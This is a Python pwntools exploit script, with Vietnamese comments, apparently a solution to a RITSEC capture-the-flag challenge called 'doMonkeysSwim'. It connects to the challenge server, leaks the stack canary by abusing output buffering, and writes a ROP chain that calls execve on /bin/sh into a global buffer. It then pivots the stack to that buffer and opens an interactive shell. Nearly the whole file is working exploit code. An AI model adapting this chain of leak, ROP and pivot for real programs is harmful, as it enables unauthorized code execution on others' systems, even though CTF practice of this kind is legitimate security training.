#!/usr/bin/env python3
from pwn import *
import time

exe = './doMonkeysSwim'
elf = context.binary = ELF(exe)

def solve():
    # p = process(exe)
    p = remote('dms.ctf.ritsec.club', 1400) # Kết nối server

    # 1. Lấy địa chỉ biến toàn cục 'bed'
    bed_addr = elf.symbols['bed']
    log.info(f"Địa chỉ 'bed': {hex(bed_addr)}")

    # 2. Leak Canary (Option 3)
    log.info("Đang tiến hành leak Canary...")
    p.sendlineafter(b">> ", b"3")
    
    # Server không flush output, ta ngủ 0.2s để server kịp nhảy vào hàm rồi ném thẳng số 3
    time.sleep(0.2)
    p.sendline(b"3")
    
    # Khi in menu mới (có chữ ">> ") server sẽ gọi fflush(stdout), lúc này
    # toàn bộ dữ liệu bị kẹt (bao gồm cả dòng Canary) sẽ được nhả ra mạng cùng lúc.
    p.recvuntil(b"That monkey holds this: ")
    canary = int(p.recvline().strip(), 16)
    log.success(f"Leaked Canary: {hex(canary)}")

    # 3. Tự Build ROP Chain cực ngắn
    rop = ROP(elf)
    pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
    pop_rsi = rop.find_gadget(['pop rsi', 'ret'])[0]
    pop_rax = rop.find_gadget(['pop rax', 'ret'])[0]
    syscall = rop.find_gadget(['syscall', 'ret'])[0]
    
    try:
        pop_rdx = rop.find_gadget(['pop rdx', 'ret'])[0]
        rdx_gadget = p64(pop_rdx) + p64(0)
    except:
        pop_rdx_rbx = rop.find_gadget(['pop rdx', 'pop rbx', 'ret'])[0]
        rdx_gadget = p64(pop_rdx_rbx) + p64(0) + p64(0)

    # Đặt Canary ở bed[0] để lừa hàm game() khi check: [RBP - 0x8] == bed[0]
    rop_payload = p64(canary)
    rop_payload += p64(0) # Padding 8 bytes cho biến Saved RBP
    
    # Bắt đầu ROP chain ở bed[16] (Return Address)
    rop_payload += p64(pop_rdi)
    rdi_offset = len(rop_payload)
    rop_payload += p64(0) # Giữ chỗ địa chỉ /bin/sh
    
    rop_payload += p64(pop_rsi) + p64(0)
    rop_payload += rdx_gadget
    rop_payload += p64(pop_rax) + p64(59)
    rop_payload += p64(syscall)

    bin_sh_addr = bed_addr + len(rop_payload)
    rop_payload = rop_payload[:rdi_offset] + p64(bin_sh_addr) + rop_payload[rdi_offset+8:]
    rop_payload += b"/bin/sh\x00"

    # 4. Ghi ROP Chain và Canary fake vào biến `bed`
    log.info("Chèn Fake Stack vào biến bed...")
    p.sendlineafter(b">> ", b"5")
    # Option 5 có fflush(stdout) đàng hoàng nên ta sendlineafter bình thường
    p.sendlineafter(b"Swap this: ", rop_payload)
    p.sendlineafter(b"With this: ", b"1")

    # 5. Khai thác Stack Pivot ở Option 4
    log.info("Thực hiện Stack Pivot qua Option 4...")
    p.sendlineafter(b">> ", b"4")
    
    # --- FIX REMOTE BUFFERING ---
    # Bỏ đợi recvuntil câu thông báo (vì nó cũng có thể kẹt trong buffer server)
    time.sleep(0.2)
    pivot_payload = b"A" * 24
    pivot_payload += p64(canary)
    pivot_payload += p64(bed_addr + 8)[:7]
    p.send(pivot_payload) # Bắt buộc dùng p.send

    # 6. Gửi Exit. Chờ chút để option 4 xử lý xong, gửi thẳng số 6 qua
    time.sleep(0.2)
    p.sendline(b"6")

    log.success("Đã gửi Exit, chuẩn bị bắt Shell...")
    p.interactive()

if __name__ == '__main__':
    solve()